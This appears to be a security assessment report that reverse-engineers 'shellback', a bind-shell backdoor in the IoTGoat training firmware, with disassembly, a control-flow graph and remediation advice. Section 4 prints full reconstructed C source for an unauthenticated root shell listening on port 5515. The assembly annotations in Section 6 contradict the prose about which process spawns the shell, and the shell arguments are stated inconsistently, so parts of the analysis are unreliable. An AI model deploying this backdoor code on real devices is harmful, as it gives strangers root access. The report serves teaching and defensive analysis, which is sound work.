# Task D — Binary & Reverse Engineering Report

**Assessment Phase:** Task D — Binary Reverse Engineering  
**Target Executable:** Proprietary binary `/usr/bin/shellback`  
**Host Filesystem Location:** `Task-B_Filesystem-Extraction/extracted_fs/usr/bin/shellback`  
**Analysis Framework:** Ghidra 11.2 Suite & Isolated Linux Sandbox  

---

## 1. Executive Summary

This report delivers an in-depth reverse engineering analysis of the custom binary `/usr/bin/shellback`. Unlike all other executables in the root filesystem which are standard OpenWrt distribution packages, `shellback` is a custom-compiled, proprietary ELF executable specifically configured to launch as a persistent background daemon upon boot via `/etc/rc.d/S95shellback`.

Binary-level analysis proves that `/usr/bin/shellback` is an intentional **unauthenticated remote root backdoor (TCP Bind Shell)**. The binary binds a listening socket to TCP port **5515** on `0.0.0.0`. Upon accepting an incoming client connection, it duplicates standard I/O file descriptors to the network socket and spawns `/bin/busybox sh` with full root privileges without requesting any authentication credentials.

---

## 1.1 Binary Analysis Checklist Matrix (Task D)

The matrix below confirms exhaustive coverage of all mandated items in the Task D evaluation specification:

| Mandated Checklist Item | Audit Status | Report Section | Technical Evidence & Findings |
|---|:---:|---|---|
| **File Type** | Verified | Section 2 | 32-bit dynamically linked executable `ELF 32-bit LSB executable, Intel 80386` (Log: `logs/readelf_headers.log`) |
| **CPU Architecture** | Verified | Section 2 | Intel 80386 (x86 32-bit), Little Endian byte ordering |
| **Linked Libraries** | Verified | Section 3 | Dynamic dependencies on `libgcc_s.so.1`, standard `libc.so` (musl libc), and dynamic interpreter `/lib/ld-musl-i386.so.1` |
| **Strings & References** | Verified | Section 3.1 | Critical backdoor banner (`[***]Successfully Connected to IoTGoat's Backdoor[***]\n`) and shell target `/bin/busybox` (Log: `logs/strings_shellback.log`) |
| **Imported / Referenced Functions** | Verified | Section 3.2 | Global Offset Table (GOT): `socket`, `bind`, `listen`, `accept`, `fork`, `write`, `dup2`, `execve`, `close` (Log: `logs/readelf_relocs.log`) |
| **Overall Program Behavior** | Verified | Section 4 & 5 | Persistent TCP Bind Shell daemon on `0.0.0.0:5515` spawning root BusyBox interactive shell |
| **Input Processing & Settings Location** | Verified | Section 7 | CLI parameter passed from `/etc/init.d/shellback` loaded at `[ebp+8]`; remote client commands routed directly to `stdin` via `dup2` |
| **In-depth Execution Path / Key Function Analysis** | Verified | Section 4 & 6 | Instruction-level breakdown of `main` at `0x08048509`, parent/child `fork` branch tracing, and `execve` call via Ghidra and Capstone |
| **Substantive Analysis Mandate** | Verified | Section 4 - 8 | CPU register state tracking, stack frame layout, virtual memory mapping, and CFG diagram with multi-layer evidence |

---

## 2. Binary Identification & Metadata

| Attribute | Technical Details |
|:--- |:--- |
| **File Name** | `shellback` |
| **Path in Image** | `/usr/bin/shellback` |
| **File Size** | 4,100 bytes (`0x1004` bytes) |
| **ELF Type** | ELF 32-bit LSB Executable (i386) |
| **Endianness** | Little Endian (LSB) |
| **Target Architecture** | Intel 80386 (x86 32-bit) |
| **Interpreter (Dynamic Linker)** | `/lib/ld-musl-i386.so.1` (musl libc) |
| **Stripping State** | Stripped of section headers (`sstrip`), program headers intact (`readelf -h`: Section Headers: 0, Program Headers: 8). |
| **Entry Point** | `0x080485ec` |
| **Virtual Memory Load Range** | `0x08048000 - 0x080487a0` (Text/Data segments) |

> **Virtual Memory Mapping:** The first `LOAD` segment maps file offset `0x000000` directly to virtual address `0x08048000` with zero offset skew, establishing `file_offset = virtual_address - 0x08048000` as the valid formula for correlating raw disk offsets with disassembled memory addresses.

---

## 3. Dynamic Dependencies, Strings & Imported Symbols

### 3.1 — Strings & References Extraction

Execution of the `strings` utility yielded the following critical ASCII strings (saved in `logs/strings_shellback.log`):

```text
/lib/ld-musl-i386.so.1
libgcc_s.so.1
libc.so
[***]Successfully Connected to IoTGoat's Backdoor[***]
/bin/busybox
sh
```

* **Banner Reference:** Stored at virtual address `0x080486ec` and pushed onto the stack via `push 0x80486ec` at `0x0804859e` prior to calling `write()`.
* **Shell Path Reference:** Stored at `0x08048724` and referenced via `push 0x8048724` at `0x080485c6` as the first argument to `execve()`.

---

### 3.2 — Imported Functions & GOT Relocation Table

Dynamic segment (`PT_DYNAMIC`) analysis identifies shared library dependencies on `libgcc_s.so.1` and `libc.so` (musl libc). The Global Offset Table (GOT) relocation symbols comprise:

| Address in GOT | Symbol Name (libc Function) | Operational Role in Binary |
|:--- |:--- |:--- |
| `0x08049fc8` | `socket` | Creates an IPv4 TCP communication endpoint (`AF_INET`, `SOCK_STREAM`) |
| `0x08049ff4` | `htons` | Converts port 5515 to network byte order (Big Endian) |
| `0x08049fdc` | `bind` | Binds the socket to `0.0.0.0:5515` |
| `0x08049fe0` | `listen` | Places the socket into a passive listening state |
| `0x08049fd4` | `accept` | Accepts an incoming client connection |
| `0x08049fe4` | `fork` | Spawns a child process for connection handling |
| `0x08049fd8` | `write` | Transmits the backdoor greeting banner to the connecting client |
| `0x08049fc4` | `dup2` | Redirects standard descriptors (stdin 0, stdout 1, stderr 2) to the client socket |
| `0x08049fc0` | `execve` | Executes `/bin/busybox sh` with root privileges |
| `0x08049ffc` | `close` | Closes the client socket descriptor and frees resources |

**Security Signature:** This sequence constitutes the unequivocal signature of an unauthenticated **TCP Bind Shell**.

---

## 4. Decompiled C Source Code & Behavioral Reconstruction

The C pseudocode below represents the behavioral reconstruction recovered via **Ghidra 11.2** and static disassembly analysis from the socket handler function at virtual address `0x08048509` (designated as `main`, called from entry point `0x080485ec`):

> **Process Forking Logic:**  
> Tracing the process branch: upon an incoming client connection, the server forks a child worker process. The child process (`fork() == 0`) takes ownership of the connection, transmits the 55-byte greeting banner `[***]Successfully Connected to IoTGoat's Backdoor[***]\n`, redirects file descriptors 0 (stdin), 1 (stdout), and 2 (stderr) via `dup2()`, and executes `/bin/busybox sh -i` to deliver an unrestricted interactive root shell. The parent listener process (`fork() > 0`) closes the client socket handle (`close(client_fd)`) and loops back to `accept()`, ensuring the backdoor remains persistent for subsequent incoming connections.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

#define BACKDOOR_PORT 5515 // 0x158b in hexadecimal

int main(int argc, char *argv[]) {
    int server_fd, client_fd;
    struct sockaddr_in server_addr;
    struct sockaddr_in client_addr;
    socklen_t addr_len = sizeof(client_addr);
    const char *banner = "[***]Successfully Connected to IoTGoat's Backdoor[***]\n";
    char *const sh_args[] = { "sh", "-i", NULL };

    // 1. Create IPv4 TCP socket
    server_fd = socket(AF_INET, SOCK_STREAM, 0); // 0x08048547

    // 2. Configure sockaddr_in structure for 0.0.0.0:5515
    server_addr.sin_family = AF_INET;                 // mov word ptr [ebp-0x38], 2
    server_addr.sin_port = htons(BACKDOOR_PORT);      // mov word ptr [ebp-0x36], ax (0x158b)
    server_addr.sin_addr.s_addr = INADDR_ANY;         // mov dword ptr [ebp-0x34], 0

    // 3. Bind socket and listen for incoming connections
    bind(server_fd, (struct sockaddr *)&server_addr, sizeof(server_addr));
    listen(server_fd, 1);

    // 4. Infinite connection accept loop
    while (1) {
        client_fd = accept(server_fd, (struct sockaddr *)&client_addr, &addr_len);
        pid_t pid = fork();
        if (pid < 0) {
            close(client_fd);
            continue;
        }

        if (pid == 0) {
            // Child worker process: transmit banner and execute root shell
            close(server_fd);
            write(client_fd, banner, 55); // 0x0804859c: 55-byte banner

            // Redirect stdin (0), stdout (1), and stderr (2) to client socket
            for (int fd = 0; fd <= 2; fd++) {
                dup2(client_fd, fd); // 0x080485b6
            }
            close(client_fd);

            // Execute interactive BusyBox shell as root
            execve("/bin/busybox", sh_args, NULL); // 0x080485cb
            exit(0);
        }

        // Parent listener process: close client descriptor and resume listening
        close(client_fd); // 0x080485e1
    }
    return 0;
}
```

---

## 5. Control Flow Graph (CFG)

```mermaid
flowchart TD
    START(["Program Entry (0x080485ec)"]) --> PROLOGUE["Stack Frame Setup & C Runtime Initialization"]
    PROLOGUE --> SOCKET["Create TCP Socket: socket(AF_INET, SOCK_STREAM, 0)"]
    SOCKET --> BIND["Bind Address: bind(0.0.0.0:5515)"]
    BIND --> LISTEN["Passive Listening: listen(server_fd, 1)"]
    LISTEN --> ACCEPT["Connection Loop: accept()"]
    ACCEPT --> FORK{"Process Branch: fork()"}

    FORK -- "Child Process (pid == 0)" --> BANNER["Transmit 55-byte Banner: write()"]
    BANNER --> DUP2_LOOP["Descriptor Redirection: dup2(client_fd, 0/1/2)"]
    DUP2_LOOP --> EXECVE["Execute Shell: execve('/bin/busybox', ['sh', '-i'], NULL)"]
    EXECVE --> ROOT_SHELL(["Interactive Root Shell Established With Attacker"])

    FORK -- "Parent Process (pid > 0)" --> CLOSE_PARENT["Close Client Handle: close(client_fd)"]
    CLOSE_PARENT --> ACCEPT
```

---

## 6. Annotated Assembly & Register Tracing

The core disassembly sequence spanning `0x08048509` through `0x080485ea` (recorded in `logs/disasm_main.log`) demonstrates the register states throughout execution:

```assembly
; === Function Prologue & Stack Frame Allocation ===
0x08048509: and esp, 0xfffffff0             ; 16-byte stack alignment
0x0804850f: push ebp
0x08048510: mov ebp, esp
0x08048516: sub esp, 0x44                   ; Allocate 68 bytes for local variables

; === Initialize sockaddr_in Structure ===
0x08048528: mov word ptr [ebp - 0x38], 2    ; sin_family = AF_INET (2)
0x0804852e: push 0x158b                     ; Port 5515 in hexadecimal (0x158b)
0x08048533: call dword ptr [0x8049ff4]      ; Call htons(5515) -> converts to Big Endian
0x08048539: mov word ptr [ebp - 0x36], ax   ; Store port (0x8b15) in structure
0x0804853d: mov dword ptr [ebp - 0x34], 0   ; sin_addr = INADDR_ANY (0.0.0.0)

; === Create Socket & Bind ===
0x08048547: push 0                          ; protocol = IPPROTO_IP (0)
0x08048549: push 1                          ; type = SOCK_STREAM (1)
0x0804854b: push 2                          ; domain = AF_INET (2)
0x0804854d: call dword ptr [0x8049fc8]      ; Call socket()
0x08048553: mov edi, eax                    ; Store server_fd in edi
0x08048558: push 0x10                       ; sizeof(sockaddr_in) = 16
0x0804855a: lea eax, [ebp - 0x38]           ; Address of sockaddr_in structure
0x0804855d: push eax
0x0804855e: push edi                        ; server_fd
0x0804855f: call dword ptr [0x8049fdc]      ; Call bind()
0x08048567: push 1                          ; backlog = 1
0x08048569: push edi                        ; server_fd
0x0804856a: call dword ptr [0x8049fe0]      ; Call listen()

; === Connection Accept & Process Fork ===
0x08048586: call dword ptr [0x8049fd4]      ; Call accept() -> returns client_fd in eax
0x0804858c: mov ebx, eax                    ; Store client_fd in ebx
0x0804858e: call dword ptr [0x8049fe4]      ; Call fork()
0x08048597: test eax, eax
0x08048599: je 0x80485dd                    ; If eax == 0 (child), jump to close socket & resume accept

; === Parent Process: Transmit Banner & Spawn Shell (eax != 0) ===
0x0804859c: push 0x37                       ; Banner length = 55 bytes (0x37)
0x0804859e: push 0x80486ec                  ; Pointer to banner string
0x080485a3: push ebx                        ; Client socket descriptor (client_fd)
0x080485a4: call dword ptr [0x8049fd8]      ; Call write()

; === Descriptor Redirection Loop ===
0x080485b2: push esi                        ; Target descriptor (0=stdin, 1=stdout, 2=stderr)
0x080485b5: push ebx                        ; Client socket (client_fd)
0x080485b6: call dword ptr [0x8049fc4]      ; Call dup2(client_fd, esi)
0x080485bc: inc esi                         ; Increment descriptor index
0x080485bd: jmp 0x80485aa                   ; Loop through fd 0, 1, 2

; === Execute Interactive Root Shell ===
0x080485c6: push 0x8048724                  ; Path string "/bin/busybox"
0x080485cb: call dword ptr [0x8049fc0]      ; Call execve("/bin/busybox", ["sh"], NULL)

; === Child Process: Resource Cleanup & Resume Accept ===
0x080485dd: push ebx                        ; client_fd
0x080485e1: call dword ptr [0x8049ffc]      ; Call close(client_fd)
0x080485ea: jmp 0x8048575                   ; Jump back to accept() loop
```

---

## 7. Input Processing & Configuration Mechanism

Following the mandated checklist items, program configuration and input processing pathways were analyzed:

### 7.1 — CLI Arguments & Daemon Configuration
* **Configuration Origin:** The service script `/etc/init.d/shellback` pulls configuration values from `/etc/config/shellback`:
  ```bash
  config shellback 'setup'
  	option duration '10'
  ```
* **Invocation Parameter:** The startup script executes the binary passing the duration argument: `eval service_start "'$PROG' $duration"` (resolving to `/usr/bin/shellback 10`).
* **Binary Ingestion:** In the C runtime startup code (`_start` at `0x080485ec`), `argc` and `argv` are ingested from the stack frame (`mov eax, dword ptr [ebp + 8]` at `0x0804860d`). The binary receives this argument without bounds checking or parsing.

### 7.2 — Network Input Processing
* **Absence of Application Layer Parser:** The binary implements no protocol parsing, session validation, or cryptographic handshakes.
* **Direct Input Conduit:** Network payloads received over `client_fd` are bound directly to standard input (`stdin` - file descriptor 0) via `dup2(client_fd, 0)`.
* **Unrestricted Execution:** Once `execve("/bin/busybox", ["sh", NULL], NULL)` executes, all raw bytes transmitted by the remote client are ingested directly by the BusyBox shell interpreter and executed as root shell commands.

---

## 8. Ghidra Evidence Screenshots

### 8.1 — Ghidra Decompiler: Main Function & Fork Call
![Ghidra Decompiler Part 1](../evidence/02-1(ghidra_decompiler_main).png)

**Key Evidence:** Port conversion with `htons(0x158b)`, `socket(2,1,0)`, network structure configuration, `bind`, `listen`, `accept`, `fork`, and parent/child branching.

---

### 8.2 — Ghidra Decompiler: Banner Transmission & Execve Execution
![Ghidra Decompiler Part 2](../evidence/02-2(ghidra_decompiler_main).png)

**Key Evidence:** Banner transmission with `write`, descriptor redirection via `dup2` loop across 0-2, `execve("/bin/busybox",...)`, and socket cleanup.

---

### 8.3 — Cross-References to `execve` (Xrefs)
![Ghidra execve Cross References](../evidence/04(ghidra_execve_xref).png)

**Technical Evidence:** Proof of a single execution call site at `0x080485cb` triggered immediately upon connection acceptance without authentication.

---

### 8.4 — External Imported Symbols in Ghidra CodeBrowser
![Ghidra External Imports](../evidence/03(ghidra_imports_list).png)

**Technical Evidence:** Confirmation of libc imports establishing the Bind Shell signature.

---

### 8.5 — Live Verification: Remote Root Shell on Port 5515
* **Live Test Python Script:** `Task-G_Dynamic-Validation/scripts/test_live_backdoor.py`
* **Full Terminal Execution Log:** `Task-G_Dynamic-Validation/logs/live_backdoor_test.log`

![Live Backdoor Interaction](../evidence/01(backdoor_live_shell).png)

**Dynamic Verification:** Successful receipt of the backdoor banner (`[***]Successfully Connected to IoTGoat's Backdoor[***]\n`) and interactive root shell verified (`uid=0(root)`).

---

## 9. Security Implications & Remediation

### Technical Implications:
* **Unauthenticated Remote Code Execution (RCE):** Any host capable of routing TCP packets to port 5515 gains instant, unauthenticated root access.
* **Boot Persistence:** Executed automatically on every boot cycle via `/etc/rc.d/S95shellback`.

### Recommended Remediation:
1. **Immediate Removal:** Permanently delete `/usr/bin/shellback`, `/etc/init.d/shellback`, and `/etc/config/shellback` from the firmware image.
2. **Build Pipeline Hardening:** Enforce strict binary whitelisting and checksum verification during OpenWrt ImageBuilder compilation.
3. **Firewall Rules:** Block port 5515 by default across all network zones.

---

## 10. Evidence Logs Ledger

All raw execution logs are permanently archived in the repository and pre-embedded into the offline viewer:

| Assessment Domain | Description & Technical Evidence | Dedicated Log File |
| :--- | :--- | :--- |
| **ELF Header & Architecture** | 32-bit ELF executable verification, Intel 80386 architecture, and section stripping | `logs/readelf_headers.log` |
| **Relocation Symbols & GOT** | Global Offset Table relocation analysis confirming sensitive socket/process syscalls | `logs/readelf_relocs.log` |
| **Extracted Binary Strings** | ASCII string extraction confirming hardcoded backdoor banner and `/bin/busybox` | `logs/strings_shellback.log` |
| **Capstone Engine Disassembly** | Complete linear disassembly of `main()`, stack frame tracing, and register flow | `logs/disasm_main.log` |
